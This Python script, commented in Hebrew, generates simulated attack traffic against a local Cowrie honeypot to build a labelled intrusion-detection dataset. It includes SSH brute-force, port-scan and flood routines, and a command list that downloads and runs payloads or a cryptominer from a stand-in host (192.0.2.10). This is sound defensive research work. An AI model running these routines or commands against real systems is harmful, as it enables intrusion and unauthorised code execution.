#!/usr/bin/env python3
"""
overnight_diverse_run.py — ריצת לילה ארוכה: תעבורה מגוונת מ-14 IP-ים בזוגות, כל זוג סוג תקיפה
אחד (127.0.0.101-114; עד 2.10: 127.0.0.2-24 אקראי), 10 סוגי דפוסי התקפה שונים, במטרה להעשיר את הדאטהסט לכ-40,000
שורות מאוחדות ולקבל תוצאות ריאליות (לא 99%+ מלאכותי).

דורש: Cowrie ו-auto_retrain.py כבר רצים ברקע (auto_retrain.py הוא זה שכותב
את השורות ל-CSV תוך כדי ריצה — הסקריפט הזה רק מייצר תעבורה אמיתית).

עוצר לבד כשמגיעים ליעד השורות, או אחרי MAX_HOURS שעות — מה שקודם.

"אמת" לבדיקה (ground truth): לכל סבב נרשם ב-data/ground_truth.csv איזה תרחיש
הורץ, מאיזה IP ומתי (בשעון של החלונות — cowrie_clock.py). כך evaluate.py יכול לבדוק
את הכללים ואת המודל מול מה שבאמת קרה — ולא רק מול התוויות שהכללים עצמם נתנו.

    python3 overnight_diverse_run.py                 # 10.5 שעות או +40,000 שורות
    python3 overnight_diverse_run.py --hours 2       # ריצה קצרה
"""

import argparse
import csv
import os

import random
import socket
import time
from datetime import datetime
from pathlib import Path

import cowrie_clock

TARGET_IP = "127.0.0.1"
SSH_PORT = 2222
TELNET_PORT = 2223

PROJECT_DIR = Path(__file__).resolve().parent
CSV_FILES = [
    PROJECT_DIR / "brute_force_dataset.csv",
    PROJECT_DIR / "ddos.csv",
    PROJECT_DIR / "port_scanning.csv",
    PROJECT_DIR / "ip_anomalies.csv",
]
LOG_PATH = Path("/tmp/overnight_run.log")
GROUND_TRUTH_PATH = PROJECT_DIR / "data" / "ground_truth.csv"
GROUND_TRUTH_FIELDS = ["run_id", "round", "src_ip", "profile", "start_clock", "end_clock", "start_local", "end_local"]

LOOPBACK_SUFFIXES = list(range(2, 25))  # 127.0.0.2 .. 127.0.0.24 -> 23 תוקפים (מצב --legacy-ips)

EXTRA_ROWS = 40000     # עוצרים אחרי שנוספו כך וכך שורות (מעל מה שהיה בהתחלה)
MAX_HOURS = 10.5
PROGRESS_CHECK_EVERY = 15

BENIGN_USERS = [("guest", "guest123"), ("test", "test1234"), ("demo", "demo2024"),
                ("operator", "operator1"), ("service", "service2024")]
DICT_PASSWORDS = ["123456", "password", "admin", "root", "qwerty", "letmein",
                   "admin123", "toor", "P@ssw0rd", "1234", "changeme", "welcome1"]


def log(msg):
    line = f"{datetime.now():%Y-%m-%d %H:%M:%S} | {msg}"
    print(line, flush=True)
    with open(LOG_PATH, "a", encoding="utf-8") as f:
        f.write(line + "\n")


def _bound_socket(source_ip, port=SSH_PORT, timeout=6):
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.bind((source_ip, 0))
    sock.settimeout(timeout)
    sock.connect((TARGET_IP, port))
    return sock


def session_benign(source_ip):
    import paramiko
    username, password = random.choice(BENIGN_USERS)
    try:
        sock = _bound_socket(source_ip)
    except OSError:
        return
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(TARGET_IP, port=SSH_PORT, username=username, password=password,
                        sock=sock, timeout=6, banner_timeout=6)
        shell = client.invoke_shell()
        time.sleep(0.3)
        for cmd in random.sample(["ls\n", "pwd\n", "whoami\n", "uname -a\n", "id\n"], k=2):
            shell.send(cmd)
            time.sleep(0.5)
        client.close()
    except Exception:
        pass


def _brute_force_burst(source_ip, attempts, delay):
    import paramiko
    for _ in range(attempts):
        try:
            sock = _bound_socket(source_ip, timeout=5)
        except OSError:
            break
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        password = random.choice(DICT_PASSWORDS)
        try:
            client.connect(TARGET_IP, port=SSH_PORT, username="root", password=password,
                            sock=sock, timeout=5, banner_timeout=5)
        except Exception:
            pass
        finally:
            try:
                client.close()
            except Exception:
                pass
        time.sleep(delay)


def session_brute_force_fast(source_ip):
    _brute_force_burst(source_ip, random.randint(25, 45), delay=0.12)


def session_brute_force_boundary(source_ip):
    _brute_force_burst(source_ip, random.randint(12, 19), delay=0.2)


def session_brute_force_slow(source_ip):
    _brute_force_burst(source_ip, random.randint(8, 16), delay=random.uniform(3.0, 7.0))


def session_port_scan_fast(source_ip):
    for _ in range(random.randint(15, 30)):
        port = random.choice([SSH_PORT, TELNET_PORT])
        try:
            sock = _bound_socket(source_ip, port=port, timeout=1.5)
            sock.close()
        except OSError:
            pass
        time.sleep(0.1)


def session_port_scan_slow(source_ip):
    for _ in range(random.randint(6, 10)):
        port = random.choice([SSH_PORT, TELNET_PORT])
        try:
            sock = _bound_socket(source_ip, port=port, timeout=2)
            sock.close()
        except OSError:
            pass
        time.sleep(random.uniform(2.0, 5.0))


def session_ddos_burst(source_ip):
    for _ in range(random.randint(60, 120)):
        try:
            sock = _bound_socket(source_ip, port=SSH_PORT, timeout=1)
            sock.close()
        except OSError:
            pass
        time.sleep(0.02)


def session_multi_stage(source_ip):
    for port in [SSH_PORT, TELNET_PORT]:
        try:
            sock = _bound_socket(source_ip, port=port, timeout=1.5)
            sock.close()
        except OSError:
            pass
        time.sleep(0.1)
    _brute_force_burst(source_ip, random.randint(3, 7), delay=0.3)
    if random.random() < 0.4:
        session_benign(source_ip)


def session_telnet_attempt(source_ip):
    try:
        sock = _bound_socket(source_ip, port=TELNET_PORT, timeout=5)
    except OSError:
        return
    try:
        sock.recv(1024)
        if random.random() < 0.5:
            username, password = random.choice(BENIGN_USERS)
        else:
            username, password = "root", random.choice(DICT_PASSWORDS)
        sock.sendall((username + "\r\n").encode())
        time.sleep(0.4)
        sock.recv(1024)
        sock.sendall((password + "\r\n").encode())
        time.sleep(0.4)
        sock.recv(1024)
    except Exception:
        pass
    finally:
        try:
            sock.close()
        except Exception:
            pass


# תוקף שנכנס בהצלחה ומנסה להוריד ולהריץ קוד (הדפוס הקלאסי של בוטנטים כמו
# Mirai). זה מה שמייצר שורות malicious ב-ip_anomalies.csv — עד עכשיו היה רק
# מקרה אחד כזה בכל הדאטה. הכתובת 192.0.2.10 שמורה לתיעוד (TEST-NET-1, RFC 5737)
# ואינה ניתנת לניתוב: Cowrie רושם את הפקודות, אבל שום קובץ לא יורד באמת.
MALWARE_HOST = "192.0.2.10"
MALWARE_COMMAND_SETS = [
    ["cd /tmp", f"wget http://{MALWARE_HOST}/bins/x86 -O .x", "chmod +x .x", "./.x"],
    ["uname -a", f"curl -s http://{MALWARE_HOST}/i.sh | sh"],
    ["cat /etc/passwd", "sudo -l", "su root"],
    ["cd /var/tmp", f"tftp -g -r mips {MALWARE_HOST}", "chmod 777 mips", "./mips"],
    [f"wget http://{MALWARE_HOST}/m.tar.gz", "tar xzf m.tar.gz", "chmod +x xmrig", "nohup ./xmrig &"],
    ["id", "chown root:root /tmp/.s", "sudo /tmp/.s"],
]


def session_malware(source_ip):
    import paramiko
    # קודם root עם סיסמה אקראית (ב-Cowrie ברירת המחדל מקבלת כמעט כל סיסמה ל-root),
    # ואם לא נכנס — משתמש "רגיל" שידוע שנכנס (כמו ב-session_benign)
    attempts = [("root", random.choice(["Xc9!vb2", "admin@2024", "s3rv3r!"])), random.choice(BENIGN_USERS)]
    for username, password in attempts:
        try:
            sock = _bound_socket(source_ip)
        except OSError:
            return
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        try:
            client.connect(TARGET_IP, port=SSH_PORT, username=username, password=password, sock=sock,
                            timeout=6, banner_timeout=6, allow_agent=False, look_for_keys=False)
        except paramiko.AuthenticationException:
            client.close()
            continue
        except Exception:
            client.close()
            return
        try:
            shell = client.invoke_shell()
            time.sleep(0.3)
            for cmd in random.choice(MALWARE_COMMAND_SETS):
                shell.send(cmd + "\n")
                time.sleep(random.uniform(0.4, 1.0))
        except Exception:
            pass
        finally:
            client.close()
        return


def session_anomalous_drop(source_ip):
    for _ in range(random.randint(3, 8)):
        try:
            sock = _bound_socket(source_ip, port=SSH_PORT, timeout=1)
            sock.close()
        except OSError:
            pass
        time.sleep(random.uniform(0.3, 1.0))


PROFILE_POOL = [
    (session_benign, 35),
    (session_brute_force_fast, 12),
    (session_brute_force_boundary, 12),
    (session_brute_force_slow, 8),
    (session_port_scan_fast, 10),
    (session_port_scan_slow, 8),
    (session_ddos_burst, 6),
    (session_multi_stage, 5),
    (session_telnet_attempt, 3),
    (session_anomalous_drop, 3),
    (session_malware, 4),
]
PROFILES, WEIGHTS = zip(*PROFILE_POOL)

# לכל כתובת "אישיות" קבועה, בזוגות: כל זוג = סוג תקיפה אחד. הראשון בזוג מריץ הרבה סבבים,
# ובעיקר את הגרסאות הקשות יותר מבין התרחישים הקיימים (איטי / על הגבול — לרוב דפוסים חדשים, כלומר
# המסלול האיטי). השני — מעט סבבים של הגרסה המהירה והמוכרת (בעיקר המסלול המהיר). תעבורה רגילה ~15%.
# כך כרטיס התוקף של כל כתובת משקף התנהגות אחת (ציון סיכון אמין), ויש הרבה יותר תקיפות מתעבורה רגילה.
# עד 2.10 כל סבב בחר כתובת אקראית מ-23 — כל כתובת עשתה הכל, וכולן הגיעו לציון 100.
# אין כאן תרחישים חדשים — רק חלוקה אחרת של התרחישים שלמעלה בין הכתובות.
# (כתובת, תרחיש, משקל) — המשקלים מסתכמים ל-100.
PAIRED_PLAN = [
    ("127.0.0.101", session_brute_force_boundary, 8), ("127.0.0.101", session_brute_force_slow, 6),
    ("127.0.0.102", session_brute_force_fast, 5),
    ("127.0.0.103", session_port_scan_slow, 9), ("127.0.0.104", session_port_scan_fast, 4),
    ("127.0.0.105", session_ddos_burst, 9), ("127.0.0.106", session_ddos_burst, 4),
    ("127.0.0.107", session_malware, 9), ("127.0.0.108", session_malware, 4),
    ("127.0.0.109", session_multi_stage, 8), ("127.0.0.110", session_multi_stage, 4),
    ("127.0.0.111", session_telnet_attempt, 7), ("127.0.0.112", session_anomalous_drop, 8),
    ("127.0.0.113", session_benign, 8), ("127.0.0.114", session_benign, 7),
]


def pick_round(legacy=False):
    """(תרחיש, כתובת) לסבב הבא."""
    if legacy:
        return random.choices(PROFILES, weights=WEIGHTS, k=1)[0], f"127.0.0.{random.choice(LOOPBACK_SUFFIXES)}"
    ip, fn, _w = random.choices(PAIRED_PLAN, weights=[w for _ip, _fn, w in PAIRED_PLAN], k=1)[0]
    return fn, ip


def current_total_rows():
    total = 0
    for path in CSV_FILES:
        if path.exists():
            with open(path, "r", encoding="utf-8", errors="ignore") as f:
                total += max(sum(1 for _ in f) - 1, 0)
    return total


def check_cowrie_reachable():
    try:
        s = socket.create_connection((TARGET_IP, SSH_PORT), timeout=3)
        s.close()
        return True
    except OSError:
        return False


def _ground_truth_writer():
    GROUND_TRUTH_PATH.parent.mkdir(parents=True, exist_ok=True)
    new = not GROUND_TRUTH_PATH.exists() or GROUND_TRUTH_PATH.stat().st_size == 0
    f = open(GROUND_TRUTH_PATH, "a", encoding="utf-8", newline="")
    w = csv.DictWriter(f, fieldnames=GROUND_TRUTH_FIELDS)
    if new:
        w.writeheader()
    return f, w


def main():
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--hours", type=float, default=MAX_HOURS, help="כמה שעות לרוץ לכל היותר")
    parser.add_argument("--extra-rows", type=int, default=EXTRA_ROWS, help="לעצור אחרי שנוספו כך וכך שורות")
    parser.add_argument("--legacy-ips", action="store_true",
                        help="כמו לפני 2.10: כל סבב מכתובת אקראית מ-127.0.0.2–24 (בלי אישיות קבועה)")
    args = parser.parse_args()
    if not check_cowrie_reachable():
        log("!!! Cowrie לא מגיב על 127.0.0.1:2222 — הפעל אותו קודם ועצור את הריצה הזו. עוצר.")
        return
    start = time.time()
    round_no = 0
    start_rows = current_total_rows()
    target = start_rows + args.extra_rows
    run_id = f"{datetime.now():%Y%m%d_%H%M%S}_{os.getpid()}"
    gt_file, gt = _ground_truth_writer()
    log(f"=== התחלת ריצת לילה {run_id}: יעד {target} שורות (+{args.extra_rows}), מקסימום {args.hours} שעות ===")
    log(f"שורות בהתחלה: {start_rows} · האמת לבדיקה נרשמת ב-{GROUND_TRUTH_PATH}")
    log("כתובות: " + ("127.0.0.2–24 אקראי (legacy)" if args.legacy_ips else
                      "זוגות לפי סוג תקיפה, 127.0.0.101–114 (תעבורה רגילה ~15%)"))
    while True:
        elapsed_hours = (time.time() - start) / 3600
        if elapsed_hours >= args.hours:
            log(f"הגענו למקסימום השעות ({args.hours}) — עוצר.")
            break
        round_no += 1
        profile_fn, source_ip = pick_round(legacy=args.legacy_ips)
        t0 = cowrie_clock.now_clock()
        try:
            profile_fn(source_ip)
        except Exception as e:
            log(f"[!] שגיאה בסבב {round_no} ({profile_fn.__name__}, {source_ip}): {e}")
        t1 = cowrie_clock.now_clock()
        gt.writerow({"run_id": run_id, "round": round_no, "src_ip": source_ip,
                     "profile": profile_fn.__name__.replace("session_", ""),
                     "start_clock": round(t0, 3), "end_clock": round(t1, 3),
                     "start_local": cowrie_clock.local_str(t0), "end_local": cowrie_clock.local_str(t1)})
        gt_file.flush()
        if round_no % PROGRESS_CHECK_EVERY == 0:
            total = current_total_rows()
            log(f"סבב {round_no} | שעות: {elapsed_hours:.2f} | שורות מאוחדות: {total}")
            if total >= target:
                log(f"הגענו ליעד ({target}+) — עוצר.")
                break
        time.sleep(random.uniform(0.2, 1.0))
    gt_file.close()
    log(f"=== סיום. סבבים: {round_no} | שעות: {(time.time()-start)/3600:.2f} | שורות סופיות: {current_total_rows()} ===")


if __name__ == "__main__":
    main()
